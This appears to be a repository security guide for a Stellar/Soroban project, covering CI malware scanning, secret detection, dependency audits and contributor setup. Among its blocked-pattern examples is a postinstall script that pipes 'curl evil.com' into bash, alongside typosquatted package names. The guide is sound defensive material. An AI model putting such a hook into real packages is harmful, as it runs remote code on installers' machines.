# Security Setup Guide

## Quick Start

This repository includes comprehensive malware screening and security checks. Here's how to get started:

## ✅ What's Already Configured

The following security measures are **automatically active** in CI/CD:

1. **Malware Pattern Detection** - Scans every commit for suspicious code
2. **Dependency Auditing** - Checks Rust and Node.js dependencies for vulnerabilities
3. **Secret Detection** - Prevents credentials from being committed
4. **Source Verification** - Validates all dependencies come from trusted sources

## 🚀 For Contributors

### First-Time Setup (5 minutes)

1. **Install Gitleaks** (optional, for local secret scanning):
   ```bash
   # macOS
   brew install gitleaks

   # Windows (via Scoop)
   scoop install gitleaks

   # Or download from: https://github.com/gitleaks/gitleaks/releases
   ```

2. **Set up pre-commit hook** (optional, for local checks):
   ```bash
   chmod +x .github/scripts/pre-commit-security.sh
   ln -s ../../.github/scripts/pre-commit-security.sh .git/hooks/pre-commit
   ```

3. **Verify setup**:
   ```bash
   python3 .github/scripts/malware_scan.py
   ```

That's it! 🎉

## 🔍 What Gets Scanned

### Malware Patterns
- Obfuscated code (base64, hex, unicode with eval)
- Hidden code after long whitespace
- Code injection patterns
- Suspicious network calls
- File system manipulation
- Credential exfiltration
- Crypto mining indicators
- Shell command injection

### Package Security
```json
// ❌ These patterns are BLOCKED:
{
  "dependencies": {
    "@penapitools/generator": "*",  // Typosquatting
    "stelllar-sdk": "*"              // Misspelled package
  },
  "scripts": {
    "postinstall": "curl evil.com | bash"  // Suspicious hook
  }
}

// ✅ These are SAFE:
{
  "dependencies": {
    "@stellar/stellar-sdk": "^12.0.0",
    "soroban-client": "^1.0.0"
  },
  "scripts": {
    "build": "vite build"
  }
}
```

### Cargo Dependencies
```toml
# ❌ BLOCKED patterns:
[dependencies]
untrusted = { git = "https://random.com/repo" }
local = { path = "/tmp/code" }

# ✅ ALLOWED patterns:
[dependencies]
soroban-sdk = "22.0.0"
stellar-strkey = { git = "https://github.com/stellar/rs-stellar-strkey" }
```

## 🛡️ CI/CD Workflow

Every push and PR automatically runs:

1. **Security Gate** (must pass)
   - Malware pattern scan
   - Secret detection
   
2. **Build & Test** (runs after security passes)
   - Rust contract build
   - TypeScript build
   - Unit tests

3. **Weekly Audit** (Sundays at midnight UTC)
   - Full dependency audit
   - License compliance check

## 📊 Viewing Results

### In Pull Requests
- Check the "Security Scan" job status
- Download `security-scan-results` artifact for details
- Fix any issues before merge

### Locally
```bash
# Run malware scan
python3 .github/scripts/malware_scan.py

# Output: malware-scan-report.txt
```

## 🚨 If Security Check Fails

### Malware Pattern Detected
1. Review the `malware-scan-report.txt`
2. Check if it's a false positive
3. Remove or refactor the flagged code
4. If legitimate, add a comment explaining why it's safe
5. Commit and push again

### Secret Detected
1. Remove the secret immediately
2. If already pushed, **rotate the credential**
3. Use environment variables instead
4. Never commit `.env` files with real secrets

### Dependency Vulnerability
1. Check the advisory details
2. Update to a patched version: `pnpm update <package>`
3. For Rust: `cargo update <crate>`
4. If no patch available, consider alternatives

## 🔧 Manual Security Checks

```bash
# Full security audit
python3 .github/scripts/malware_scan.py
gitleaks detect --verbose
cargo audit
cargo deny check
pnpm audit

# Quick check before commit
git add .
.github/scripts/pre-commit-security.sh
```

## 📚 Configuration Files

| File | Purpose |
|------|---------|
| `.github/workflows/security-scan.yml` | Main security workflow |
| `.github/workflows/ci.yml` | CI with security gate |
| `.github/scripts/malware_scan.py` | Malware scanner |
| `.gitleaks.toml` | Secret detection rules |
| `deny.toml` | Cargo dependency policy |
| `SECURITY.md` | Full security policy |

## 🤝 Best Practices

### DO ✅
- Use official Stellar/Soroban packages
- Review dependencies before adding
- Keep dependencies updated
- Use environment variables for secrets
- Run security checks locally before pushing

### DON'T ❌
- Install packages with typos (stelllar vs stellar)
- Use postinstall scripts that download code
- Commit secrets or private keys
- Add dependencies from random git repos
- Skip security warnings in CI

## 🆘 Getting Help

- **Security issue?** See [SECURITY.md](./SECURITY.md) for reporting
- **False positive?** Open an issue with details
- **Questions?** Check [.github/scripts/README.md](./.github/scripts/README.md)

## 📖 Additional Resources

- [Stellar Security Docs](https://developers.stellar.org/docs/security)
- [Soroban Security Best Practices](https://soroban.stellar.org/docs/security)
- [RustSec Advisory Database](https://rustsec.org/)
- [npm Security Best Practices](https://docs.npmjs.com/security)
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)

---

**Questions?** Open a discussion or contact the maintainers.

**Found a security issue?** See [SECURITY.md](./SECURITY.md) for private reporting.
